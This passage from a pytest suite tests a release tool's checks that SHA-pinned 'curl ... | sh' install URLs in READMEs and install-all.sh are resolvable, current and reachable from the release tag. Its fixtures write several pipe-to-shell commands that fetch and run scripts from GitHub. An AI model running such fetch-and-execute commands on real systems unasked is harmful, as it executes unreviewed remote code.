            check=True,
        ).stdout.strip()

    # Model the release PR's squash merge.
    fake_pr_merge(cwd=root, branch=release_branch, title="chore: release v0.2.0")

    # Land the README pin after the release merge.
    _readme_pin(detect(root)).land(
        "0.2.0",
        dry_run=False,
        merge=fake_pr_merge,
        resolve_repo=lambda _root: "punt-labs/test-pkg",
    )

    # Read the SHA out of README.md itself — not out of git log — so the
    # test would fail if _land_readme_sha_pin were a no-op that left the
    # stale pre-release SHA in place. The install URL uses a 7-40 hex
    # placeholder segment between "punt-labs/proj/" and "/install.sh"
    # (or the org name we happen to have here); grab whichever hex SHA
    # appears after the last "/" before "install.sh".
    readme = (root / "README.md").read_text()
    match = re.search(r"/([0-9a-fA-F]{7,40})/install\.sh", readme)
    assert match is not None, f"README.md has no SHA-pinned install URL: {readme!r}"
    pinned_sha = match.group(1)

    # (a) The SHA must resolve in the local object DB. A pin taken before
    # the merge fails exactly here — a dangling object that survives briefly and
    # then gets pruned; the resolve here is a proxy for "the release tag's
    # CI checkout will actually see this commit."
    show = subprocess.run(
        ["git", "show", f"{pinned_sha}:install.sh"],
        cwd=d,
        capture_output=True,
        text=True,
        check=True,
    ).stdout
    assert show == (root / "install.sh").read_text()

    # (b) The SHA must be reachable from main (not a dangling commit).
    ancestor = subprocess.run(
        ["git", "merge-base", "--is-ancestor", pinned_sha, "main"], cwd=d
    )
    assert ancestor.returncode == 0, (
        f"pinned SHA {pinned_sha} is not reachable from main — a dangling "
        "commit. It resolves via git show only because the object hasn't "
        "been pruned yet."
    )


# --- _phase11_verify: profile SHA ---


def _get_install_all_sha(sibling: Path) -> str:
    """Return the git commit SHA that last touched install-all.sh in sibling."""
    result = subprocess.run(
        ["git", "log", "-1", "--format=%H", "--", "install-all.sh"],
        cwd=str(sibling),
        check=True,
        capture_output=True,
        text=True,
    )
    return result.stdout.strip()


def _setup_verify_project(
    tmp_path: Path,
    version: str = "0.1.0",
) -> tuple[Path, Path]:
    """Set up a project with all Phase 11 verify checks passing except profile SHA.

    Returns (root, github_sibling).
    """
    root = _make_release_project(tmp_path)
    d = str(root)

    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=d,
    )

    # Stamp changelog
    changelog = root / "CHANGELOG.md"
    changelog.write_text(
        f"# Changelog\n\n## [{version}] - 2026-03-28\n\n### Added\n\n- Init\n"
    )
    _git(["add", "CHANGELOG.md"], cwd=d)
    _git(["commit", "-m", "stamp changelog"], cwd=d)

    # Tag after all commits so HEAD matches
    _git(["tag", f"v{version}"], cwd=d)

    # Get the install.sh SHA from the project repo
    install_sha = subprocess.run(
        ["git", "log", "-1", "--format=%H", "--", "install.sh"],
        cwd=d,
        check=True,
        capture_output=True,
        text=True,
    ).stdout.strip()

    # Create .github sibling with install-all.sh referencing valid project SHA
    sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                f'curl -fsSL "$GH/proj/{install_sha}/install.sh" | sh\n'
            ),
        },
    )

    # Create claude-plugins sibling with marketplace entry
    _make_sibling(
        tmp_path,
        "claude-plugins",
        {
            ".claude-plugin/marketplace.json": json.dumps(
                {
                    "plugins": [
                        {
                            "name": "proj",
                            "version": version,
                            "source": {
                                "url": "https://github.com/punt-labs/proj.git",
                                "ref": f"v{version}",
                            },
                        }
                    ]
                }
            ),
        },
    )

    return root, sibling


# Exact argv prefix of the Phase 11 PyPI probe (everything but the trailing
# ``<pkg>==<ver>``). Single source of truth: the mock predicate and the
# regression test both match against this, so a change to the probe's shape
# fails loudly here rather than silently falling through to a real command.
_PYPI_PROBE_CMD: tuple[str, ...] = (
    "uv",
    "pip",
    "install",
    "--dry-run",
    "--no-deps",
    "--no-cache",
    "--reinstall",
)


def _patch_pypi_probe(
    monkeypatch: pytest.MonkeyPatch, *, present: bool = True
) -> list[tuple[list[str], dict[str, object]]]:
    """Fake the Phase 11 PyPI probe so verify runs offline.

    Phase 11 checks a published version with the exact ``_PYPI_PROBE_CMD`` argv
    plus a trailing ``<pkg>==<ver>`` and reads only the exit code: 0 means the
    version resolves from the index, non-zero means it is absent. This intercepts
    only that exact command, returns the requested outcome, and leaves every
    other ``_run`` call to the real implementation. No ``pip`` binary is
    involved. Returns the list of intercepted ``(cmd, kwargs)`` pairs so callers
    can assert the probe ran exactly once and inspect its ``cwd``.
    """

    calls: list[tuple[list[str], dict[str, object]]] = []

    def patched_run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if len(cmd) == len(_PYPI_PROBE_CMD) + 1 and tuple(cmd[:-1]) == _PYPI_PROBE_CMD:
            calls.append((list(cmd), {"cwd": cwd, "timeout": timeout}))
            return subprocess.CompletedProcess(
                args=cmd,
                returncode=0 if present else 1,
                stdout="",
                stderr="" if present else "unsatisfiable",
            )
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    monkeypatch.setattr(release, "_run", patched_run)
    return calls


def _setup_fully_passing_verify(tmp_path: Path, version: str) -> Path:
    """Build a project where every Phase 11 check passes but the PyPI probe.

    Extends _setup_verify_project by pinning the profile README to the real
    install-all.sh commit, so the only remaining variable is the PyPI probe's
    exit code — flip it with ``_patch_pypi_probe(present=...)``.
    """
    root, sibling = _setup_verify_project(tmp_path, version)
    sha = _get_install_all_sha(sibling)
    profile_dir = sibling / "profile"
    profile_dir.mkdir(parents=True, exist_ok=True)
    (profile_dir / "README.md").write_text(
        "# Punt Labs\n\n"
        f"curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/{sha}"
        "/install-all.sh | sh\n"
    )
    _git(["add", "profile/README.md"], cwd=str(sibling))
    _git(["commit", "-m", "add profile"], cwd=str(sibling))
    return root


def test_phase11_verify_cli_only_project_runs_all_applicable_checks(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Phase 11 must run cleanly against a CLI-only project — install.sh
    present, no plugin.json at all — exercising every applicable check
    without assuming the plugin/marketplace shape every other Phase 11
    fixture carries.
    """
    version = "0.1.0"
    root = tmp_path / "proj"
    root.mkdir()
    _init_git_repo(root)

    (root / "pyproject.toml").write_text(
        f'[project]\nname = "test-pkg"\nversion = "{version}"\n\n'
        "[project.scripts]\ntest-cli = 'test_pkg:main'\n"
    )
    src = root / "src" / "test_pkg"
    src.mkdir(parents=True)
    (src / "__init__.py").write_text(f'__version__ = "{version}"\n')
    (src / "py.typed").write_text("")

    (root / "install.sh").write_text(
        f'#!/bin/sh\nPACKAGE="test-pkg"\nVERSION="{version}"\n'
        'uv tool install --force "$PACKAGE==$VERSION"\n'
    )
    (root / "README.md").write_text(
        "# test-pkg\n\n```bash\ncurl -fsSL "
        "https://raw.githubusercontent.com/punt-labs/proj/main/install.sh"
        " | sh\n```\n"
    )
    (root / "CHANGELOG.md").write_text(
        f"# Changelog\n\n## [{version}] - 2026-03-28\n\n### Added\n\n- Init\n"
    )

    workflows_dir = root / ".github" / "workflows"
    workflows_dir.mkdir(parents=True)
    (workflows_dir / "release.yml").write_text("")

    d = str(root)
    _git(["add", "."], cwd=d)
    _git(["commit", "-m", "scaffold"], cwd=d)
    _git(["fetch", "origin"], cwd=d)
    _git(["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"], cwd=d)
    _git(["tag", f"v{version}"], cwd=d)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)

    github_sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                f'curl -fsSL "$GH/proj/{install_sha}/install.sh" | sh\n'
            ),
        },
    )
    sha = _get_install_all_sha(github_sibling)
    profile_dir = github_sibling / "profile"
    profile_dir.mkdir(parents=True, exist_ok=True)
    (profile_dir / "README.md").write_text(
        "# Punt Labs\n\n"
        f"curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/{sha}"
        "/install-all.sh | sh\n"
    )
    _git(["add", "profile/README.md"], cwd=str(github_sibling))
    _git(["commit", "-m", "add profile"], cwd=str(github_sibling))

    _patch_pypi_probe(monkeypatch)

    info = detect(root)
    assert info.is_plugin is False
    assert info.is_hybrid is False

    # Should not raise — every applicable check (tag, pyproject, __init__.py,
    # changelog, install-all.sh, profile SHA, PyPI) passes; the plugin.json
    # and marketplace checks correctly do not run at all for this shape.
    _phase11_verify(info, version, dry_run=False)


def test_phase11_verify_profile_sha_passes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Profile SHA check passes when README contains a resolvable SHA."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)

    _patch_pypi_probe(monkeypatch)

    info = detect(root)

    # Should NOT raise — all checks pass including profile SHA
    _phase11_verify(info, version, dry_run=False)


def _assert_failed_checks(
    out: str, names: list[str], detail: str, *, on: str | None = None
) -> None:
    """Assert Phase 11's printed output shows exactly these failed checks.

    ``_phase11_verify`` raises one generic error for every cause; the verdict
    lines it prints (``out``) say which check failed. ``detail`` must appear
    on the failed line of the check named ``on`` (default: the first name) —
    not on another check's line, a passing line, or surrounding output.
    """
    # rich wraps by terminal width, so flatten first, then cut into one
    # segment per verdict line at each marker that starts a printed line.
    verdicts = re.split(r"(?=[✓✗▶⚠] |Error: )", _flat(out))
    failed = [line.strip() for line in verdicts if line.startswith("✗ ")]
    failed_names = [
        m.group(1) for line in failed if (m := re.match(r"✗ ([^:]+):", line))
    ]
    assert failed_names == names
    owner = on or names[0]
    owned = [
        line for name, line in zip(failed_names, failed, strict=True) if name == owner
    ]
    assert any(detail in line for line in owned), (owner, owned)


def test_phase11_verify_profile_sha_fails_bad_sha(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Profile SHA check fails when README contains a non-resolvable SHA."""
    version = "0.1.0"
    root, sibling = _setup_verify_project(tmp_path, version)

    # Add profile/README.md with a bogus SHA that won't resolve
    bogus_sha = "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef"
    profile_dir = sibling / "profile"
    profile_dir.mkdir(parents=True, exist_ok=True)
    (profile_dir / "README.md").write_text(
        "# Punt Labs\n\n"
        f"curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/{bogus_sha}"
        "/install-all.sh | sh\n"
    )
    _git(["add", "profile/README.md"], cwd=str(sibling))
    _git(["commit", "-m", "add profile with bad SHA"], cwd=str(sibling))

    _patch_pypi_probe(monkeypatch)

    info = detect(root)

    # Should raise ReleaseError — profile SHA does not resolve
    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)
    _assert_failed_checks(capsys.readouterr().out, ["profile SHA"], "does not resolve")


def test_phase11_verify_profile_sha_fails_stale(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Profile SHA check fails when the pin resolves but predates the merge.

    A resolvable pin whose content lacks the project's current install SHA
    serves the previous installer — the exact one-commit-behind failure the
    propagation phase exists to prevent.
    """
    version = "0.1.0"
    root, sibling = _setup_verify_project(tmp_path, version)
    sd = str(sibling)

    # Create an OLDER commit whose install-all.sh carries a stale project
    # SHA, then restore the current content on top of it.
    current_content = (sibling / "install-all.sh").read_text()
    stale_content = (
        '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
        'curl -fsSL "$GH/proj/aabb001/install.sh" | sh\n'
    )
    (sibling / "install-all.sh").write_text(stale_content)
    _git(["add", "install-all.sh"], cwd=sd)
    _git(["commit", "-m", "stale entry"], cwd=sd)
    stale_commit = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=sd,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    (sibling / "install-all.sh").write_text(current_content)
    _git(["add", "install-all.sh"], cwd=sd)
    _git(["commit", "-m", "current entry"], cwd=sd)

    # Profile pins the stale commit — it resolves, but its content is old
    profile_dir = sibling / "profile"
    profile_dir.mkdir(parents=True, exist_ok=True)
    (profile_dir / "README.md").write_text(
        "# Punt Labs\n\n"
        f"curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/"
        f"{stale_commit}/install-all.sh | sh\n"
    )
    _git(["add", "profile/README.md"], cwd=sd)
    _git(["commit", "-m", "add stale profile pin"], cwd=sd)

    _patch_pypi_probe(monkeypatch)

    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)
    _assert_failed_checks(capsys.readouterr().out, ["profile SHA"], "stale — lacks")


def test_phase11_verify_skips_when_github_absent(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    skips: SkipRecorder,
) -> None:
    """Skip both .github checks in Phase 11 when the sibling is absent.

    An unavailable optional sibling is not an invalid published artifact.
    """
    version = "0.1.0"
    root, sibling = _setup_verify_project(tmp_path, version)

    # Remove the .github sibling so _resolve_sibling(".github") returns None.
    shutil.rmtree(sibling)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    # Must NOT raise — the two .github checks are skipped, all others pass.
    _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    assert "SKIPPED" in out
    assert "manual" in out.lower()
    # The skip must not be rendered as a failed check.
    assert "✗ install-all.sh" not in out
    assert "✗ profile SHA" not in out
    # Recorded (once, deduplicated) for the end-of-run recap.
    assert len(skips.drain()) == 1


def test_phase11_verify_fails_when_install_all_missing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Present .github sibling but no install-all.sh → still a hard failure.

    Only the absent-sibling case is tolerated. A resolvable .github sibling that
    lacks install-all.sh is a genuine misconfiguration and must still fail.
    """
    version = "0.1.0"
    root, sibling = _setup_verify_project(tmp_path, version)

    # Sibling resolves, but its install-all.sh is gone.
    (sibling / "install-all.sh").unlink()

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)
    _assert_failed_checks(
        capsys.readouterr().out,
        ["install-all.sh", "profile SHA"],
        "install-all.sh not found",
    )


# --- install SHA pins must be ancestors of the release, not just
# resolvable objects with matching content ---


def test_phase11_verify_install_all_sha_passes_when_ancestor_of_tag(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """The install-all.sh SHA passes when it is on the tag's history."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "install-all.sh" in out
    assert "✗ install-all.sh" not in out


def test_phase11_verify_install_all_sha_fails_when_not_ancestor_of_tag(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """Reject a resolvable installer SHA outside the tag's history, even if its
    VERSION matches the release.
    """
    version = "0.1.0"
    root, sibling = _setup_verify_project(tmp_path, version)
    d = str(root)

    # A commit that resolves via `git show` and still matches VERSION, but
    # lives on a branch that never merges into main — unreachable from the
    # tag even though the object is present in the local database.
    _git(["checkout", "-b", "stale-branch"], cwd=d)
    (root / "install.sh").write_text(
        '#!/bin/sh\nPACKAGE="test-pkg"\nVERSION="0.1.0"\n'
        "# unrelated edit on an unmerged branch\n"
        'uv tool install --force "$PACKAGE==$VERSION"\n'
    )
    _git(["add", "install.sh"], cwd=d)
    _git(["commit", "-m", "stale branch edit"], cwd=d)
    stale_sha = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=d,
        check=True,
        capture_output=True,
        text=True,
    ).stdout.strip()
    _git(["checkout", "main"], cwd=d)

    # Pin install-all.sh to the stale, unreachable commit instead of the
    # real one _setup_verify_project wrote.
    content = (sibling / "install-all.sh").read_text()
    new_content = re.sub(
        r"/proj/[0-9a-fA-F]{7,40}/install\.sh",
        f"/proj/{stale_sha}/install.sh",
        content,
    )
    assert new_content != content, "fixture regex did not match the pinned SHA"
    (sibling / "install-all.sh").write_text(new_content)
    _git(["add", "install-all.sh"], cwd=str(sibling))
    _git(["commit", "-m", "pin stale sha"], cwd=str(sibling))

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    # "ancestor" alone — Rich word-wraps the detail message at console width,
    # so a multi-word phrase like "not an ancestor of ..." can be split across
    # a line break by the renderer even though the underlying string is one
    # contiguous sentence.
    out = capsys.readouterr().out
    _assert_failed_checks(
        out, ["install-all.sh", "profile SHA"], "not an ancestor of v0.1.0"
    )
    assert "✗ install-all.sh" in out
    assert "ancestor" in out


def test_phase11_verify_profile_sha_passes_when_ancestor_of_main(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """The profile pin passes when it is reachable from .github's main."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "✗ profile SHA" not in out


def test_phase11_verify_profile_sha_fails_when_not_ancestor_of_main(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """Reject a profile pin that is not reachable from .github main, even when
    the pinned install-all.sh is byte-identical to the merged version.
    """
    version = "0.1.0"
    root, sibling = _setup_verify_project(tmp_path, version)
    sd = str(sibling)

    _git(["checkout", "-b", "dangling-branch"], cwd=sd)
    _git(["commit", "--allow-empty", "-m", "dangling"], cwd=sd)
    dangling_sha = subprocess.run(
        ["git", "rev-parse", "HEAD"],
        cwd=sd,
        check=True,
        capture_output=True,
        text=True,
    ).stdout.strip()
    _git(["checkout", "main"], cwd=sd)

    profile_dir = sibling / "profile"
    profile_dir.mkdir(parents=True, exist_ok=True)
    (profile_dir / "README.md").write_text(
        "# Punt Labs\n\n"
        f"curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/"
        f"{dangling_sha}/install-all.sh | sh\n"
    )
    _git(["add", "profile/README.md"], cwd=sd)
    _git(["commit", "-m", "add dangling profile pin"], cwd=sd)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    # See the analogous comment above — check for the single word rather
    # than the full phrase, which Rich may word-wrap across a line break.
    out = capsys.readouterr().out
    _assert_failed_checks(out, ["profile SHA"], "not an ancestor of .github main")
    assert "✗ profile SHA" in out
    assert "ancestor" in out


# --- profile SHA marketplace-pin chain for marketplace-only plugins ---


def _marketplace_json(project_version: str) -> str:
    return json.dumps(
        {
            "plugins": [
                {
                    "name": "proj",
                    "version": project_version,
                    "source": {
                        "url": "https://github.com/punt-labs/proj.git",
                        "ref": f"v{project_version}",
                    },
                }
            ]
        }
    )


def _setup_marketplace_only_verify_project(
    tmp_path: Path, version: str, *, pinned_marketplace_version: str
) -> tuple[Path, Path, Path]:
    """Build a marketplace-only plugin project for profile-SHA tests.

    Returns ``(root, github_sibling, claude_plugins_sibling)``. The
    claude-plugins sibling's HEAD always carries ``version`` (so check 5,
    Marketplace, always passes against the working tree); the ``.github``
    commit the profile pins carries ``pinned_marketplace_version`` in its
    own historical marketplace.json instead — set the two equal for a
    passing chain, or different to model a stale pin.
    """
    root = _make_language_none_plugin_project(tmp_path)
    d = str(root)
    _git(["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"], cwd=d)

    changelog = root / "CHANGELOG.md"
    changelog.write_text(
        f"# Changelog\n\n## [{version}] - 2026-03-28\n\n### Added\n\n- Init\n"
    )
    _git(["add", "CHANGELOG.md"], cwd=d)
    _git(["commit", "-m", "stamp changelog"], cwd=d)
    _git(["tag", f"v{version}"], cwd=d)

    cp_sibling = _make_sibling(
        tmp_path,
        "claude-plugins",
        {
            ".claude-plugin/marketplace.json": _marketplace_json(
                pinned_marketplace_version
            )
        },
    )
    pinned_cp_sha = subprocess.run(
        ["git", "log", "-1", "--format=%H"],
        cwd=str(cp_sibling),
        check=True,
        capture_output=True,
        text=True,
    ).stdout.strip()

    if pinned_marketplace_version != version:
        (cp_sibling / ".claude-plugin" / "marketplace.json").write_text(
            _marketplace_json(version)
        )
        _git(["add", "."], cwd=str(cp_sibling))
        _git(["commit", "-m", "bump to current version"], cwd=str(cp_sibling))

    github_sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                f'curl -fsSL "$GH/claude-plugins/{pinned_cp_sha}/install.sh" | sh\n'
                "for plugin in prfaq proj z-spec; do\n"
                '  claude plugin install "$plugin@punt-labs"\n'
                "done\n"
            )
        },
    )
    github_sha = _get_install_all_sha(github_sibling)
    profile_dir = github_sibling / "profile"
    profile_dir.mkdir(parents=True, exist_ok=True)
    (profile_dir / "README.md").write_text(
        "# Punt Labs\n\n"
        f"curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/{github_sha}"
        "/install-all.sh | sh\n"
    )
    _git(["add", "profile/README.md"], cwd=str(github_sibling))
    _git(["commit", "-m", "add profile"], cwd=str(github_sibling))

    return root, github_sibling, cp_sibling


def test_phase11_verify_profile_sha_marketplace_chain_passes(tmp_path: Path) -> None:
    """A marketplace-only plugin's profile SHA verifies via the pin chain."""
    version = "0.1.0"
    root, _github, _cp = _setup_marketplace_only_verify_project(
        tmp_path, version, pinned_marketplace_version=version
    )
    info = detect(root)

    # Should NOT raise — the pinned claude-plugins commit's marketplace.json
    # already carries the current version/ref.
    _phase11_verify(info, version, dry_run=False)


def test_phase11_verify_profile_sha_marketplace_chain_stale_version(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A stale claude-plugins pin behind the current version fails loud."""
    version = "0.1.0"
    root, _github, _cp = _setup_marketplace_only_verify_project(
        tmp_path, version, pinned_marketplace_version="0.0.9"
    )
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)
    _assert_failed_checks(capsys.readouterr().out, ["profile SHA"], "version=0.0.9")


def test_phase11_verify_profile_sha_marketplace_chain_no_claude_plugins_pin(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """No claude-plugins pin in install-all.sh at all is a genuine failure."""
    version = "0.1.0"
    root = _make_language_none_plugin_project(tmp_path)
    d = str(root)
    _git(["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"], cwd=d)
    changelog = root / "CHANGELOG.md"
    changelog.write_text(
        f"# Changelog\n\n## [{version}] - 2026-03-28\n\n### Added\n\n- Init\n"
    )
    _git(["add", "CHANGELOG.md"], cwd=d)
    _git(["commit", "-m", "stamp changelog"], cwd=d)
    _git(["tag", f"v{version}"], cwd=d)

    _make_sibling(
        tmp_path,
        "claude-plugins",
        {".claude-plugin/marketplace.json": _marketplace_json(version)},
    )

    github_sibling = _make_sibling(
        tmp_path,
        ".github",
        {
            "install-all.sh": (
                '#!/bin/sh\nGH="https://raw.githubusercontent.com/punt-labs"\n'
                "for plugin in prfaq proj z-spec; do\n"
                '  claude plugin install "$plugin@punt-labs"\n'
                "done\n"
            )
        },
    )
    github_sha = _get_install_all_sha(github_sibling)
    profile_dir = github_sibling / "profile"
    profile_dir.mkdir(parents=True, exist_ok=True)
    (profile_dir / "README.md").write_text(
        "# Punt Labs\n\n"
        f"curl -fsSL https://raw.githubusercontent.com/punt-labs/.github/{github_sha}"
        "/install-all.sh | sh\n"
    )
    _git(["add", "profile/README.md"], cwd=str(github_sibling))
    _git(["commit", "-m", "add profile"], cwd=str(github_sibling))

    info = detect(root)
    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)
    _assert_failed_checks(
        capsys.readouterr().out,
        ["profile SHA"],
        "no claude-plugins pin in install-all.sh",
    )


def test_phase11_verify_profile_sha_marketplace_chain_missing_sibling(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A claude-plugins pin that cannot be checked (sibling absent) fails.

    Unlike the tolerated ``.github``-absent case, a marketplace-only plugin
    with no resolvable claude-plugins sibling genuinely cannot be verified —
    this is a real defect, not a meta-repo shape to skip.
    """
    version = "0.1.0"
    root, _github, cp_sibling = _setup_marketplace_only_verify_project(
        tmp_path, version, pinned_marketplace_version=version
    )
    shutil.rmtree(cp_sibling)

    info = detect(root)
    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)
    _assert_failed_checks(
        capsys.readouterr().out,
        ["marketplace", "profile SHA"],
        "claude-plugins sibling not found",
        on="profile SHA",
    )


def test_phase11_verify_profile_sha_direct_url_path_unaffected(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Use the direct URL for a hybrid project with install.sh; a plugin manifest
    alone does not select marketplace-chain verification.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    _patch_pypi_probe(monkeypatch)
    info = detect(root)
    assert info.is_plugin is True
    assert (root / "install.sh").exists()

    # Should NOT raise — unchanged direct-URL behavior.
    _phase11_verify(info, version, dry_run=False)


def test_phase_summary_recaps_skipped_propagation(
    tmp_path: Path, capsys: pytest.CaptureFixture[str], skips: SkipRecorder
) -> None:
    """End-of-run summary recaps recorded skips and drains them.

    A skip recorded mid-run must be re-surfaced at the end, because Phase 11
    is not a backstop and a scrolled-past warning must never be the only
    notice.
    """

    root = _make_release_project(tmp_path)
    info = detect(root)

    skips.record("SKIPPED — manual action required: verify ../.github by hand")
    capsys.readouterr()  # discard the inline warning emitted by record()

    ops = _fault_ops()
    ReleasePipeline((), ops=ops).summarize(
        info,
        "0.2.0",
        dry_run=False,
        project=ReleaseProject(info, ops=ops),
        skips=skips,
    )

    out = capsys.readouterr().out
    assert "Manual action required" in out
    assert "verify ../.github by hand" in out
    # drain() inside the summary consumed the notice — nothing left to recap.
    assert skips.drain() == ()


def test_absent_github_dedups_to_single_recap_across_phases(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, skips: SkipRecorder
) -> None:
    """`.github` absent for a whole run → exactly ONE recap bullet.

    Phase 10a (propagation) and both Phase 11 checks (install-all.sh, profile
    SHA) all skip for the same reason and describe the same manual remediation.
    They record through one shared template so _skips collapses them to a single
    notice, rather than flooding the operator with duplicate warnings for one
    root cause — the common meta-repo case where .github never resolves.
    """
    version = "0.1.0"
    root, sibling = _setup_verify_project(tmp_path, version)

    # .github absent for the entire run.
    shutil.rmtree(sibling)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    # Phase 10a records its propagation skip; Phase 11 records two verify skips.
    _propagate_install_all(info, version, dry_run=False)
    _phase11_verify(info, version, dry_run=False)

    # All three collapse to a single deduplicated recap line: the shared
    # template, filled in for this project and release.
    assert skips.drain() == (GITHUB_ABSENT_SKIP.format(name="proj", ver=version),)


# --- Phase 11: README pin check ---


def test_phase11_verify_readme_pin_passes_when_ancestor_of_tag(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """A README SHA-pinned install URL passes when it is on the tag's history."""
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://raw.githubusercontent.com/punt-labs/proj/{install_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme sha"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    _phase11_verify(info, version, dry_run=False)  # must not raise

    out = capsys.readouterr().out
    assert "README pin" in out
    assert "✗ README pin" not in out


def test_phase11_verify_readme_pin_fails_when_pinned_to_previous_release(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Require the current install.sh commit in README, not just an ancestor of
    the release tag.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    stale_sha = _git_out(["rev-list", "--max-parents=0", "HEAD"], cwd=d)

    (root / "README.md").write_text(
        "# proj\n\ncurl -fsSL "
        f"https://raw.githubusercontent.com/punt-labs/proj/{stale_sha}"
        "/install.sh | sh\n"
    )
    _git(["add", "README.md"], cwd=d)
    _git(["commit", "-m", "pin readme to a stale, but ancestor, commit"], cwd=d)

    _patch_pypi_probe(monkeypatch)
    info = detect(root)

    with pytest.raises(ReleaseError, match="Some verification checks failed"):
        _phase11_verify(info, version, dry_run=False)

    out = capsys.readouterr().out
    _assert_failed_checks(out, ["README pin"], "stale — expected")
    assert "✗ README pin" in out
    assert "stale" in out


def test_phase11_verify_readme_pin_catches_stale_pin_among_multiple(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Every install snippet's pin is checked, not just the first.

    A README with a correct SHA in one snippet and a stale SHA (the repo's
    own root commit — reachable from the tag, but not the current
    install.sh commit) in another (e.g. a --no-plugin variant hand-edited
    or missed by the landing PR) must still fail — verifying only the
    first regex match would let the second, wrong pin through undetected.
    """
    version = "0.1.0"
    root = _setup_fully_passing_verify(tmp_path, version)
    d = str(root)

    install_sha = _git_out(["log", "-1", "--format=%H", "--", "install.sh"], cwd=d)
